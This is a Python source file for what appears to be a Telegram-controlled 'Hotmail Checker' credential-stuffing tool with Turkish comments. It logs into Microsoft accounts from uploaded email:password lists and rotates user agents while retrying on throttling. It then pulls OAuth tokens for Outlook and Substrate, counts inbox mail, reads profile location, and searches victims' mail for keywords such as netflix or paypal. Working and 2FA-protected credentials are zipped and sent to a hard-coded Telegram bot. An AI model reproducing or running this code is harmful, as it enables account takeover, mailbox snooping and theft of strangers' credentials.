# main.py — Railway + Telegram bot, multi-scan, dedup
# xensar
import random
import re
import shutil
import sys
import threading
import time
import uuid
import zipfile
from concurrent.futures import ThreadPoolExecutor, as_completed
from pathlib import Path
from urllib.parse import quote, unquote

import requests

# ---- AYARLAR ----
THREADS = 10
KEYWORDS = ""
# -----------------

TMP_PATH = Path("/tmp/octohit")
COMBO_DIR = TMP_PATH / "combos"
ZIP_PATH = TMP_PATH / "zips"
LOCK = threading.Lock()
COUNTERS = {"valid": 0, "bad": 0, "error": 0, "hit": 0, "2fa": 0, "done": 0, "total": 0}
T_START = time.time()
STOP_FLAG = threading.Event()
RUNNING = threading.Event()

HIT_LIST = []
TWOFA_LIST = []
VALID_LIST = []
COMBO_FILES = []  # yüklenen combo dosyaları (Path)

# ---- telegram (sabit) ----
TG_TOKEN = "8650751018:AAECBCA3Db_A0Aoviv9E_DiKzqauv-bsCm8"
TG_CHAT = "7969180514"
TG_LOCK = threading.Lock()
TG_STATUS_MSG_ID = None
TG_LAST_EDIT = 0
TG_BOT_THREAD = None
TG_POLL_OFFSET = 0


class C:
    R = "\033[0m"
    B = "\033[1m"
    DIM = "\033[2m"
    RED = "\033[91m"
    GRN = "\033[92m"
    YEL = "\033[93m"
    MAG = "\033[95m"
    CYN = "\033[96m"
    GRY = "\033[90m"


def log(msg, color=""):
    with LOCK:
        sys.stdout.write(f"{color}{msg}{C.R}\n")
        sys.stdout.flush()


def banner():
    print()
    print(f"{C.MAG}{C.B}╔══════════════════════════════════════╗{C.R}")
    print(f"{C.MAG}{C.B}║{C.R}   {C.B}HOTMAIL CHECKER{C.R}  {C.DIM}·  xensar{C.R}          {C.MAG}{C.B}║{C.R}")
    print(f"{C.MAG}{C.B}╚══════════════════════════════════════╝{C.R}")
    print()


def tg_enabled():
    return bool(TG_TOKEN and TG_CHAT)


def tg_api(method, **kwargs):
    if not TG_TOKEN:
        return None
    try:
        with TG_LOCK:
            r = requests.post(
                f"https://api.telegram.org/bot{TG_TOKEN}/{method}",
                json=kwargs,
                timeout=15,
            )
            return r.json() if r.status_code == 200 else None
    except Exception:
        return None


def tg_send(text, parse="HTML"):
    return tg_api("sendMessage", chat_id=TG_CHAT, text=text, parse_mode=parse, disable_web_page_preview=True)


def tg_edit(msg_id, text):
    return tg_api("editMessageText", chat_id=TG_CHAT, message_id=msg_id, text=text, parse_mode="HTML", disable_web_page_preview=True)


def tg_send_doc(path, caption=""):
    if not tg_enabled():
        return None
    try:
        with open(path, "rb") as f:
            with TG_LOCK:
                r = requests.post(
                    f"https://api.telegram.org/bot{TG_TOKEN}/sendDocument",
                    data={"chat_id": TG_CHAT, "caption": caption, "parse_mode": "HTML"},
                    files={"document": f},
                    timeout=60,
                )
        return r.json() if r.status_code == 200 else None
    except Exception:
        return None


def tg_download(file_id, dest):
    """Telegram'dan dosya indir."""
    try:
        r = requests.get(f"https://api.telegram.org/bot{TG_TOKEN}/getFile", params={"file_id": file_id}, timeout=15)
        if r.status_code != 200 or not r.json().get("ok"):
            return False
        file_path = r.json()["result"]["file_path"]
        r2 = requests.get(f"https://api.telegram.org/file/bot{TG_TOKEN}/{file_path}", timeout=60)
        if r2.status_code != 200:
            return False
        dest.write_bytes(r2.content)
        return True
    except Exception:
        return False


def tg_test():
    if not tg_enabled():
        return False, "token veya chat boş"
    try:
        r = requests.get(f"https://api.telegram.org/bot{TG_TOKEN}/getMe", timeout=10)
        if r.status_code != 200 or not r.json().get("ok"):
            return False, "token geçersiz"
        bot_name = r.json().get("result", {}).get("username", "?")
        return True, bot_name
    except Exception as e:
        return False, str(e)[:60]


def status_text():
    total = COUNTERS["total"] or 1
    done = COUNTERS["done"]
    pct = int(100 * done / total)
    return (
        f"⚡️ <b>Tarama Devam Ediyor!</b>\n\n"
        f"📊 İlerleme: {done}/{total} (%{pct})\n"
        f"✔️ HIT: {COUNTERS['valid']}\n"
        f"🔒 2FA: {COUNTERS['2fa']}\n"
        f"❌ BAD: {COUNTERS['bad']}\n"
        f"🔑 Keyword Hit: {COUNTERS['hit']}\n\n"
        f"🛑 /stop"
    )


def status_text_done(reason="Bitti"):
    total = COUNTERS["total"] or 1
    done = COUNTERS["done"]
    return (
        f"🏁 <b>{reason}</b>\n\n"
        f"📊 Toplam: {done}/{total}\n"
        f"✔️ HIT: {COUNTERS['valid']}\n"
        f"🔒 2FA: {COUNTERS['2fa']}\n"
        f"❌ BAD: {COUNTERS['bad']}\n"
        f"🔑 Keyword Hit: {COUNTERS['hit']}\n\n"
        f"xensar"
    )


def status_update_loop():
    global TG_STATUS_MSG_ID, TG_LAST_EDIT
    while RUNNING.is_set():
        time.sleep(3)
        if not TG_STATUS_MSG_ID or not RUNNING.is_set():
            continue
        now = time.time()
        if now - TG_LAST_EDIT < 2.5:
            continue
        TG_LAST_EDIT = now
        tg_edit(TG_STATUS_MSG_ID, status_text())


def bot_poll_loop():
    global TG_POLL_OFFSET, KEYWORDS, THREADS
    if not tg_enabled():
        return
    try:
        r = tg_api("getUpdates", offset=-1, limit=1)
        if r and r.get("ok") and r.get("result"):
            TG_POLL_OFFSET = r["result"][-1]["update_id"]
    except Exception:
        pass

    while True:
        try:
            r = tg_api("getUpdates", offset=TG_POLL_OFFSET + 1, timeout=20, limit=10)
            if not r or not r.get("ok"):
                time.sleep(3)
                continue
            for u in r.get("result", []):
                TG_POLL_OFFSET = u["update_id"]
                msg = u.get("message", {})
                chat_id = str(msg.get("chat", {}).get("id", ""))
                if chat_id != TG_CHAT:
                    continue

                # dosya yükleme
                if msg.get("document"):
                    doc = msg["document"]
                    fname = doc.get("file_name", "combo.txt")
                    if not fname.endswith(".txt"):
                        tg_send("⚠️ sadece .txt dosyası")
                        continue
                    dest = COMBO_DIR / f"{int(time.time())}_{fname}"
                    COMBO_DIR.mkdir(parents=True, exist_ok=True)
                    if tg_download(doc["file_id"], dest):
                        COMBO_FILES.append(dest)
                        cnt = len(load_combos(dest))
                        tg_send(f"✅ <b>{fname}</b> yüklendi — {cnt} combo\nToplam dosya: {len(COMBO_FILES)}\n\n/scan ile tara")
                    else:
                        tg_send("✗ indirilemedi")
                    continue

                text = (msg.get("text") or "").strip()
                low = text.lower()

                if low.startswith("/start"):
                    tg_send(
                        "👋 <b>Hotmail Checker</b>\n\n"
                        "Combo dosyası (.txt) at → /scan ile tara\n"
                        "/files — yüklü dosyalar\n"
                        "/clear — dosyaları sil\n"
                        "/kw netflix,paypal — keyword\n"
                        "/threads 15 — thread\n"
                        "/status — durum\n"
                        "/stop — durdur + zip"
                    )
                elif low.startswith("/files"):
                    if not COMBO_FILES:
                        tg_send("📂 yüklü dosya yok")
                    else:
                        lines = [f"📂 <b>{len(COMBO_FILES)} dosya:</b>"]
                        for f in COMBO_FILES:
                            lines.append(f"  • {f.name} — {len(load_combos(f))} combo")
                        tg_send("\n".join(lines))
                elif low.startswith("/clear"):
                    for f in COMBO_FILES:
                        try:
                            f.unlink()
                        except Exception:
                            pass
                    COMBO_FILES.clear()
                    tg_send("🗑 dosyalar silindi")
                elif low.startswith("/kw"):
                    kw = text[3:].strip()
                    KEYWORDS = kw
                    if kw:
                        tg_send(f"🔑 keyword: <code>{kw}</code>")
                    else:
                        tg_send("🔑 keyword temizlendi")
                elif low.startswith("/threads"):
                    parts = text.split()
                    if len(parts) < 2:
                        tg_send(f"thread: {THREADS} (1-30)")
                        continue
                    try:
                        THREADS = max(1, min(30, int(parts[1])))
                        tg_send(f"⚙️ thread: {THREADS}")
                    except ValueError:
                        tg_send("geçersiz sayı")
                elif low.startswith("/scan"):
                    if RUNNING.is_set():
                        tg_send("⚠️ zaten tarama var — /stop")
                        continue
                    if not COMBO_FILES:
                        tg_send("📂 önce combo dosyası at")
                        continue
                    threading.Thread(target=run_scan, daemon=True).start()
                elif low.startswith("/stop"):
                    if RUNNING.is_set():
                        STOP_FLAG.set()
                        tg_send("🛑 <b>Durduruluyor...</b>")
                    else:
                        tg_send("⚠️ aktif tarama yok")
                elif low.startswith("/status"):
                    if RUNNING.is_set():
                        tg_send(status_text())
                    else:
                        tg_send("⚠️ aktif tarama yok")
        except Exception:
            time.sleep(3)


def start_bot():
    global TG_BOT_THREAD
    if not tg_enabled():
        return
    TG_BOT_THREAD = threading.Thread(target=bot_poll_loop, daemon=True)
    TG_BOT_THREAD.start()


def run_scan():
    """Combo dosyalarını birleştir, dedup, tara."""
    global T_START, TG_STATUS_MSG_ID

    if not COMBO_FILES:
        return

    all_lists = [load_combos(f) for f in COMBO_FILES]
    total_raw = sum(len(l) for l in all_lists)
    combos = dedup_combos(all_lists)
    dup_count = total_raw - len(combos)

    if not combos:
        tg_send("✗ geçerli combo yok")
        return

    COUNTERS.update({"valid": 0, "bad": 0, "error": 0, "hit": 0, "2fa": 0, "done": 0, "total": len(combos)})
    HIT_LIST.clear()
    TWOFA_LIST.clear()
    VALID_LIST.clear()
    STOP_FLAG.clear()
    RUNNING.set()
    T_START = time.time()

    r = tg_send(status_text())
    if r and r.get("ok"):
        TG_STATUS_MSG_ID = r["result"]["message_id"]
        threading.Thread(target=status_update_loop, daemon=True).start()
    else:
        TG_STATUS_MSG_ID = None

    if dup_count:
        tg_send(f"🧹 dedup: {dup_count} tekrar silindi — {len(combos)} combo taranacak")

    log(f"{C.B}başlıyor{C.R} — {len(combos)} combo · {THREADS} thread", C.CYN)

    with ThreadPoolExecutor(max_workers=THREADS) as pool:
        futs = [pool.submit(worker, e, p, KEYWORDS) for e, p in combos]
        for _ in as_completed(futs):
            pass

    RUNNING.clear()

    reason = "Durduruldu" if STOP_FLAG.is_set() else "Bitti"
    log(f"{C.B}{reason}{C.R} — valid:{COUNTERS['valid']} bad:{COUNTERS['bad']} 2fa:{COUNTERS['2fa']} hit:{COUNTERS['hit']}", C.CYN)

    if TG_STATUS_MSG_ID:
        tg_edit(TG_STATUS_MSG_ID, status_text_done(reason))
    else:
        tg_send(status_text_done(reason))

    zf = make_zip()
    if zf:
        tg_send_doc(zf, caption=f"📦 <b>{reason}</b>\nvalid:{COUNTERS['valid']} · 2fa:{COUNTERS['2fa']} · hit:{COUNTERS['hit']}\nxensar")
    else:
        tg_send("📦 Sonuç yok")


def substrate_headers(token, cid):
    return {
        "Authorization": f"Bearer {token}",
        "X-AnchorMailbox": f"CID:{cid}",
        "Accept": "application/json",
        "Content-Type": "application/json",
        "User-Agent": "Outlook-Android/2.0",
        "X-Routing-Hint": f"CID:{cid}",
        "Pragma": "no-cache",
    }


def random_ua():
    return random.choice(
        [
            "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36",
            "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36",
            "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36",
            "Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:121.0) Gecko/20100101 Firefox/121.0",
        ]
    )


def build_result(email, pw, domain, status, reason, info=None):
    return {
        "email": email.strip(),
        "pw": pw.strip(),
        "domain": domain,
        "status": status,
        "reason": reason,
        "info": info or {},
    }


def ensure_dirs():
    for p in (TMP_PATH, TMP_PATH / "valid", TMP_PATH / "hits", ZIP_PATH, COMBO_DIR):
        p.mkdir(parents=True, exist_ok=True)


def save(resp):
    ensure_dirs()
    line = f"{resp['email']}:{resp['pw']}\n"

    if resp["status"] == "valid":
        with open(TMP_PATH / "valid" / "hitxensar.txt", "a", encoding="utf-8") as f:
            f.write(line)
    elif resp["status"] == "2fa":
        with open(TMP_PATH / "valid" / "2faxensar.txt", "a", encoding="utf-8") as f:
            f.write(line)


def check_account(email, pw, search_q=None):
    email = email.strip().lower()
    domain = email.split("@")[-1] if "@" in email else "?"

    keywords = []
    if search_q:
        keywords = [kw.strip() for kw in search_q.replace(",", "\n").splitlines() if kw.strip()]

    max_retries = 3

    for attempt in range(max_retries):
        if STOP_FLAG.is_set():
            return build_result(email, pw, domain, "error", "stopped")
        session = requests.Session()
        try:
            ua = random_ua()

            auth_resp = session.get(
                "https://login.live.com/oauth20_authorize.srf"
                "?client_id=00000000402B5328"
                "&redirect_uri=https://login.live.com/oauth20_desktop.srf"
                "&scope=service::user.auth.xboxlive.com::MBI_SSL"
                "&display=touch&response_type=token&locale=en",
                headers={"User-Agent": ua},
                timeout=10,
            )
            if auth_resp.status_code != 200:
                if attempt < max_retries - 1:
                    time.sleep(0.3)
                    continue
                return build_result(email, pw, domain, "error", f"connect failed ({auth_resp.status_code})")

            ppft_m = re.search(r'value=\\"(.+?)\\"', auth_resp.text)
            if not ppft_m:
                if attempt < max_retries - 1:
                    time.sleep(0.3)
                    continue
                return build_result(email, pw, domain, "error", "no PPFT")
            ppft = ppft_m.group(1)

            urlpost_m = re.search(r'\\"urlPost\\":\\"([^\\"]+)\\"', auth_resp.text) or re.search(
                r'"urlPost":"([^"]+)"', auth_resp.text
            )
            if not urlpost_m:
                if attempt < max_retries - 1:
                    time.sleep(0.3)
                    continue
                return build_result(email, pw, domain, "error", "no urlPost")
            urlpost = urlpost_m.group(1)

            post_resp = session.post(
                urlpost,
                data={
                    "i13": "1",
                    "login": email,
                    "loginfmt": email,
                    "type": "11",
                    "LoginOptions": "1",
                    "passwd": pw,
                    "ps": "2",
                    "PPFT": ppft,
                    "PPSX": "PassportR",
                    "NewUser": "1",
                    "FoundMSAs": "",
                    "fspost": "0",
                    "i21": "0",
                    "CookieDisclosure": "0",
                    "IsFidoSupported": "0",
                    "i19": "9960",
                },
                headers={
                    "User-Agent": ua,
                    "Origin": "https://login.live.com",
                    "Content-Type": "application/x-www-form-urlencoded",
                    "Referer": auth_resp.url,
                },
                allow_redirects=False,
                timeout=10,
            )
            loc1 = post_resp.headers.get("Location", "")
            pplstate = session.cookies.get("PPLState") or ""

            if "access_token=" not in loc1 and pplstate != "1":
                post_text = (post_resp.text or "").lower()
                if "incorrect" in post_text or "doesn" in post_text:
                    return build_result(email, pw, domain, "bad", "invalid credentials")
                if any(k in post_text for k in ("too many", "rate limit", "temporarily", "try again", "locked")):
                    if attempt < max_retries - 1:
                        time.sleep(0.5)
                        continue
                    return build_result(email, pw, domain, "error", "throttled")
                if "passkey" in post_text or "sign in another way" in post_text:
                    return build_result(email, pw, domain, "2fa", "passkey/2FA required")
                if attempt < max_retries - 1:
                    time.sleep(0.3)
                    continue
                return build_result(email, pw, domain, "error", "no token in response")

            cid = (post_resp.cookies.get("MSPCID") or uuid.uuid4().hex[:16]).upper()
            ms_token = None

            def try_token(url):
                try:
                    r = session.get(url, headers={"User-Agent": ua}, allow_redirects=False, timeout=10)
                    loc = r.headers.get("Location", "")
                    if "access_token=" in loc:
                        return unquote(loc.split("access_token=")[1].split("&")[0])
                except Exception:
                    pass
                return None

            ms_token = ms_token or try_token(
                "https://login.live.com/oauth20_authorize.srf?client_id=0000000048170EF2"
                "&redirect_uri=https://login.live.com/oauth20_desktop.srf"
                f"&scope={quote('https://substrate.office.com/User-Internal.ReadWrite')}"
                "&response_type=token&prompt=none"
            )
            ms_token = ms_token or try_token(
                "https://login.live.com/oauth20_authorize.srf?client_id=0000000048170EF2"
                "&redirect_uri=https://login.live.com/oauth20_desktop.srf"
                "&scope=service::outlook.office.com::MBI_SSL"
                "&response_type=token&prompt=none"
            )
            if not ms_token:
                try:
                    r = session.get(
                        "https://login.live.com/oauth20_authorize.srf?client_id=0000000048170EF2"
                        "&redirect_uri=https://login.live.com/oauth20_desktop.srf"
                        f"&scope={quote('https://substrate.office.com/User-Internal.ReadWrite')}"
                        "&display=touch&response_type=token&locale=en",
                        headers={"User-Agent": ua},
                        timeout=10,
                    )
                    if "access_token=" in r.url:
                        ms_token = unquote(r.url.split("access_token=")[1].split("&")[0])
                except Exception:
                    pass

            location = "Unknown"
            if ms_token:
                try:
                    pr = session.get(
                        "https://substrate.office.com/profileb2/v2.0/me/V1Profile",
                        headers={
                            "Authorization": f"Bearer {ms_token}",
                            "X-AnchorMailbox": f"CID:{cid}",
                            "User-Agent": "Outlook-Android/2.0",
                        },
                        timeout=10,
                    )
                    if pr.status_code == 200:
                        location = (pr.json().get("accounts") or [{}])[0].get("location", "Unknown")
                except Exception:
                    pass

            inbox_count = 0
            if ms_token:
                try:
                    sr = session.post(
                        f"https://outlook.live.com/owa/{email}/startupdata.ashx?app=Mini&n=0",
                        headers={
                            "authorization": f"Bearer {ms_token}",
                            "x-owa-sessionid": str(uuid.uuid4()),
                            "X-AnchorMailbox": f"CID:{cid}",
                            "User-Agent": "Outlook-Android/2.0",
                        },
                        data="",
                        timeout=10,
                    )
                    if sr.status_code == 200:
                        m = re.search(r'"TotalCount":(\d+)', sr.text)
                        inbox_count = int(m.group(1)) if m else 0
                except Exception:
                    pass

                if inbox_count == 0:
                    try:
                        sid = str(uuid.uuid4())
                        sr = session.post(
                            "https://substrate.office.com/search/api/v2/query",
                            headers=substrate_headers(ms_token, cid),
                            json={
                                "Cvid": sid,
                                "Scenario": {"Name": "owa.react"},
                                "TimeZone": "UTC",
                                "TextDecorations": "Off",
                                "EntityRequests": [
                                    {
                                        "EntityType": "Conversation",
                                        "ContentSources": ["Exchange"],
                                        "Filter": {"Or": [{"Term": {"DistinguishedFolderName": "msgfolderroot"}}]},
                                        "From": 0,
                                        "Query": {"QueryString": "*"},
                                        "Size": 1,
                                        "Sort": [{"Field": "Time", "SortDirection": "Desc"}],
                                    }
                                ],
                                "LogicalId": sid,
                            },
                            timeout=10,
                        )
                        if sr.status_code == 200:
                            inbox_count = sr.json()["EntitySets"][0]["ResultSets"][0].get("Total", 0)
                    except Exception:
                        pass

            kw_details = {}
            if keywords and ms_token:
                search_headers = {
                    "Authorization": f"Bearer {ms_token}",
                    "X-AnchorMailbox": f"CID:{cid}",
                }

                def search_kw(kw):
                    query = f"from:{kw}" if "@" in kw else kw
                    sid = str(uuid.uuid4())
                    payload = {
                        "Cvid": sid,
                        "Scenario": {"Name": "owa.react"},
                        "TimeZone": "UTC",
                        "TextDecorations": "Off",
                        "EntityRequests": [
                            {
                                "EntityType": "Conversation",
                                "ContentSources": ["Exchange"],
                                "Filter": {
                                    "Or": [
                                        {"Term": {"DistinguishedFolderName": "msgfolderroot"}},
                                        {"Term": {"DistinguishedFolderName": "DeletedItems"}},
                                    ]
                                },
                                "From": 0,
                                "Query": {"QueryString": query},
                                "Size": 25,
                                "Sort": [
                                    {"Field": "Score", "SortDirection": "Desc", "Count": 3},
                                    {"Field": "Time", "SortDirection": "Desc"},
                                ],
                                "EnableTopResults": True,
                                "TopResultsCount": 3,
                            }
                        ],
                        "LogicalId": sid,
                    }
                    try:
                        r = session.post(
                            "https://substrate.office.com/search/api/v2/query",
                            headers={
                                **search_headers,
                                "Accept": "application/json",
                                "User-Agent": "Outlook-Android/2.0",
                                "X-Routing-Hint": f"CID:{cid}",
                            },
                            json=payload,
                            timeout=10,
                        )
                        if r.status_code != 200:
                            return
                        total_count = 0
                        try:
                            total_count = r.json()["EntitySets"][0]["ResultSets"][0].get("Total", 0)
                        except Exception:
                            pass
                        if total_count <= 0:
                            return
                        subject = "N/A"
                        for pat in ('"Subject":"', '"Topic":"', '"Preview":"'):
                            m = re.search(pat + r'([^"]+)', r.text)
                            if m and m.group(1):
                                subject = m.group(1)[:100]
                                break
                        with LOCK:
                            kw_details[kw] = [{"subject": subject, "count": total_count}]
                    except Exception:
                        pass

                with ThreadPoolExecutor(max_workers=min(len(keywords), 6)) as pool:
                    list(pool.map(search_kw, keywords))

            if not ms_token and inbox_count == 0 and not kw_details:
                return build_result(email, pw, domain, "error", "flagged (no mail access)")

            return build_result(
                email,
                pw,
                domain,
                "valid",
                "ok",
                info={
                    "inbox": inbox_count,
                    "total": inbox_count,
                    "kw_match": 1 if kw_details else 0,
                    "kw_details": kw_details,
                    "location": location,
                },
            )

        except requests.Timeout:
            if attempt < max_retries - 1:
                time.sleep(0.3)
                continue
            return build_result(email, pw, domain, "error", "timeout")
        except requests.ConnectionError as e:
            if attempt < max_retries - 1:
                time.sleep(0.3)
                continue
            return build_result(email, pw, domain, "error", f"connection: {str(e)[:40]}")
        except Exception as e:
            if attempt < max_retries - 1:
                time.sleep(0.3)
                continue
            return build_result(email, pw, domain, "error", str(e)[:60])

    return build_result(email, pw, domain, "error", "oauth failed after retries")


def worker(email, pw, search_q):
    if STOP_FLAG.is_set():
        return None
    res = check_account(email, pw, search_q)
    if res is None:
        return None

    save(res)

    with LOCK:
        COUNTERS["done"] += 1
        st = res["status"]
        if st == "valid":
            COUNTERS["valid"] += 1
            VALID_LIST.append(f"{res['email']}:{res['pw']}")
            if res["info"].get("kw_match"):
                COUNTERS["hit"] += 1
                HIT_LIST.append(f"{res['email']}:{res['pw']}")
        elif st == "2fa":
            COUNTERS["2fa"] += 1
            TWOFA_LIST.append(f"{res['email']}:{res['pw']}")
        elif st == "bad":
            COUNTERS["bad"] += 1
        else:
            COUNTERS["error"] += 1
    return res


def load_combos(path):
    combos = []
    p = Path(path)
    if not p.exists():
        return combos
    with open(p, "r", encoding="utf-8", errors="ignore") as f:
        for raw in f:
            raw = raw.strip()
            if not raw or ":" not in raw:
                continue
            email, pw = raw.split(":", 1)
            if "@" in email and pw:
                combos.append((email.strip(), pw.strip()))
    return combos


def dedup_combos(combo_lists):
    seen = set()
    result = []
    for lst in combo_lists:
        for email, pw in lst:
            key = f"{email.lower()}:{pw}"
            if key in seen:
                continue
            seen.add(key)
            result.append((email, pw))
    return result


def make_zip():
    ensure_dirs()
    ts = time.strftime("%Y%m%d_%H%M%S")
    zip_name = f"xensar_{ts}.zip"
    zip_file = ZIP_PATH / zip_name
    tmp_dir = ZIP_PATH / f"tmp_{ts}"
    tmp_dir.mkdir(parents=True, exist_ok=True)

    if HIT_LIST:
        (tmp_dir / "hitxensar.txt").write_text("\n".join(HIT_LIST) + "\n", encoding="utf-8")
    if TWOFA_LIST:
        (tmp_dir / "2faxensar.txt").write_text("\n".join(TWOFA_LIST) + "\n", encoding="utf-8")
    if VALID_LIST:
        (tmp_dir / "allxensar.txt").write_text("\n".join(VALID_LIST) + "\n", encoding="utf-8")

    if not any((HIT_LIST, TWOFA_LIST, VALID_LIST)):
        shutil.rmtree(tmp_dir, ignore_errors=True)
        return None

    with zipfile.ZipFile(zip_file, "w", zipfile.ZIP_DEFLATED) as zf:
        for f in tmp_dir.iterdir():
            zf.write(f, arcname=f.name)

    shutil.rmtree(tmp_dir, ignore_errors=True)
    return zip_file


def main():
    banner()

    if tg_enabled():
        ok, info = tg_test()
        if ok:
            print(f"{C.GRN}✓ telegram: @{info}{C.R}")
            tg_send("🚀 <b>Checker başladı</b>\ncombo dosyası at → /scan")
            start_bot()
        else:
            print(f"{C.RED}✗ telegram: {info}{C.R}")
            sys.exit(1)
    else:
        print(f"{C.RED}telegram ayarı yok{C.R}")
        sys.exit(1)

    while True:
        time.sleep(60)


if __name__ == "__main__":
    main()
          
